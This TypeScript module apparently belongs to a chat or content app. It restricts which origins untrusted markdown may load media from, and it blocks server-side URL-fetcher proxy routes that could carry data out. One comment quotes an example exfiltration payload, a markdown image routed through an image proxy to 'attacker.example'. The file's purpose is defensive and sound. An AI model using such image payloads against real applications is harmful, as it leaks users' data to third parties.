import { readRegisteredAdapter, subscribeRegisteredAdapter } from './embed-auth-adapter-registry';

/**
 * Where the app loads from: the page, and the origins the host sanctions in
 * `EmbedAuthAdapter.allowedOrigins` (the gateway of a native shell, whose page
 * origin is `capacitor://` / `tauri://`). Untrusted markdown may load media
 * only from here; `embedAuthedFetch` sends the bearer only here.
 */
export interface AppOrigins {
  /** The page's root URL (`https://host/`, `capacitor://localhost/`); `null` on the server, where there is no page. */
  readonly pageUrl: string | null;
  readonly allowedOrigins: readonly string[];
  /**
   * The host's own storage (`ChatRuntime.endpoints.supabaseStorageOrigin`): untrusted markdown may also load what
   * anyone can read there. Never a place the bearer is sent to, so it is apart from `allowedOrigins`.
   */
  readonly storageOrigin?: string;
}

/** The server's answer, and the first one a hydrating client gives: only relative URLs belong to the app. */
export const SERVER_APP_ORIGINS: AppOrigins = Object.freeze({ pageUrl: null, allowedOrigins: Object.freeze([]) });

/** Base relative URLs resolve against without a page: only a relative URL lands on it. */
const SERVER_PAGE_URL = 'http://app.invalid/';

let snapshot: AppOrigins = SERVER_APP_ORIGINS;

/**
 * The app's origins now. Same object until they change, so it can be a
 * `useSyncExternalStore` snapshot (`subscribeAppOrigins` reports the change).
 */
export function readAppOrigins(): AppOrigins {
  if (typeof window === 'undefined') return SERVER_APP_ORIGINS;
  // The page's root, not its full URL: only the origin decides, and a snapshot
  // that changed with every `?tab=` would re-parse every markdown body on the
  // page. Parsed from `href` rather than read from `window.location.origin`:
  // tests mock `window.location` as a plain object without an `origin` field.
  let pageUrl: string;
  try {
    pageUrl = new URL('/', window.location.href).href;
  } catch {
    return SERVER_APP_ORIGINS;
  }
  const allowedOrigins = readRegisteredAdapter<{ allowedOrigins?: readonly string[] }>()?.allowedOrigins ?? [];
  if (
    snapshot.pageUrl !== pageUrl ||
    snapshot.allowedOrigins.length !== allowedOrigins.length ||
    snapshot.allowedOrigins.some((origin, i) => origin !== allowedOrigins[i])
  ) {
    snapshot = { pageUrl, allowedOrigins: [...allowedOrigins] };
  }
  return snapshot;
}

/** Called when a host registers, replaces or clears its auth adapter, which can change `allowedOrigins`. */
export const subscribeAppOrigins: (listener: () => void) => () => void = subscribeRegisteredAdapter;

/** Scheme and host, not `URL.origin`, which is `"null"` for a `capacitor://` page. */
function isOnPage(target: URL, page: URL): boolean {
  return target.protocol === page.protocol && target.host === page.host;
}

/** Whether `target` is on the page's own origin rather than on an origin the host sanctioned. */
export function isPageOriginUrl(target: URL, origins: AppOrigins = readAppOrigins()): boolean {
  return isOnPage(target, new URL(origins.pageUrl ?? SERVER_PAGE_URL));
}

/** `url` resolved against the page when it belongs to the app, otherwise `null`. */
export function resolveAppOriginUrl(url: string, origins: AppOrigins = readAppOrigins()): URL | null {
  let page: URL;
  let target: URL;
  try {
    page = new URL(origins.pageUrl ?? SERVER_PAGE_URL);
    target = new URL(url, page);
  } catch {
    return null;
  }
  if (isOnPage(target, page)) return target;
  if (target.protocol !== 'http:' && target.protocol !== 'https:') return null;
  return origins.allowedOrigins.includes(target.origin) ? target : null;
}

/**
 * Paths on the app's origin that fetch a URL from their query string on the server: the hub's image proxy, OG scraper and
 * video poster, and Next's image optimizer in front of them. To the browser they are the app; the request still reaches
 * the URL they are given, so `![](/api/image-proxy?url=https://attacker.example/?d=…)` leaks as a third-party image does.
 * Matched at any segment boundary, so a prefix in front of them (a tenant's `/content/` proxy to the hub) matches too.
 *
 * The list lives here, not with each host, because the host that renders the markdown is not always the one that owns
 * the fetcher: OpenFrame renders it and reaches the hub's under `/content/`. A new hub route that fetches a URL from its
 * query string is added here, and a deleted one stays until no hub that serves it is left (`api/og-placeholder`).
 */
const URL_FETCHER_PATH_RE =
  /(?:^|\/)(?:api\/image-proxy|api\/(?:blog\/)?og-scraper|api\/og-placeholder|api\/video-poster|_next\/image)(?:\/|$)/i;

/**
 * The hub's generated images (`/images/<name>.png`), which reach out only for what these name: `src` an address, `outlet`
 * a host whose icon is looked up (the host itself can carry data). A host may keep plain pictures in a folder of that
 * name too, so one with neither is a picture like any other.
 */
const GENERATED_IMAGE_FETCH_PARAMS = ['src', 'outlet'];
const GENERATED_IMAGE_PATH_RE = /(?:^|\/)images\/[\w-]+\.png(?:\/|$)/i;

/**
 * Whether `target` is one of the URL fetchers, decided on the path a server routes: percent-decoded, with repeated
 * slashes and backslashes read as one slash. A path that does not decode is treated as one: a media URL has no reason
 * to carry a broken escape.
 */
function isUrlFetcher({ pathname, searchParams }: URL): boolean {
  let decoded: string;
  try {
    decoded = decodeURIComponent(pathname);
  } catch {
    return true;
  }
  const path = decoded.replace(/[\\/]+/g, '/');
  return (
    URL_FETCHER_PATH_RE.test(path) ||
    (GENERATED_IMAGE_FETCH_PARAMS.some(name => searchParams.has(name)) && GENERATED_IMAGE_PATH_RE.test(path))
  );
}

/** The folder of a storage origin anyone can read: its files, and nothing that runs or answers for someone. */
const PUBLIC_STORAGE_PATH = '/storage/v1/object/public/';

/** Whether `url` is a public file of the host's own storage. The URL is resolved first, so `..` cannot leave the folder. */
function isPublicStorageUrl(url: string, { storageOrigin }: AppOrigins): boolean {
  if (!storageOrigin) return false;
  try {
    const target = new URL(url);
    return target.origin === new URL(storageOrigin).origin && target.pathname.startsWith(PUBLIC_STORAGE_PATH);
  } catch {
    return false;
  }
}

/**
 * Whether untrusted markdown may load media from `url`: it is the app's, and not one of the app's URL fetchers, or it
 * is a public file of the host's own storage.
 * A third-party `<img src>` is a request the content's author receives, with whatever the URL carries, and so is a
 * fetcher's. Pass `origins` to decide against a snapshot (a render that must give the server's answer while it
 * hydrates); it defaults to the app's origins now.
 */
export function isAppMediaUrl(url: string, origins: AppOrigins = readAppOrigins()): boolean {
  const target = resolveAppOriginUrl(url, origins);
  return target !== null ? !isUrlFetcher(target) : isPublicStorageUrl(url, origins);
}

/**
 * The URL a notice names for blocked media, as `absoluteHttpUrl` gives it. For one of the app's URL fetchers it is the
 * URL the fetcher was given (`url=`, `src=`, the host `outlet=`, through a fetcher in front of another), so the notice names the site the
 * request ends up at rather than the app.
 */
export function blockedMediaUrl(url: string, origins: AppOrigins = readAppOrigins()): string | null {
  let current = url.trim();
  for (let hop = 0; hop < 3; hop++) {
    const target = resolveAppOriginUrl(current, origins);
    if (!target || !isUrlFetcher(target)) break;
    const outlet = target.searchParams.get('outlet');
    const inner = target.searchParams.get('url') ?? target.searchParams.get('src') ?? (outlet && `https://${outlet}`);
    if (!inner) break;
    current = inner.trim();
  }
  return absoluteHttpUrl(current, origins);
}

/**
 * `url` as an absolute http(s) URL against `origins`' page, for a notice to
 * name its host; `null` when it is not http(s).
 */
export function absoluteHttpUrl(url: string, origins: AppOrigins = readAppOrigins()): string | null {
  try {
    const resolved = new URL(url.trim(), origins.pageUrl ?? SERVER_PAGE_URL);
    return resolved.protocol === 'http:' || resolved.protocol === 'https:' ? resolved.href : null;
  } catch {
    return null;
  }
}
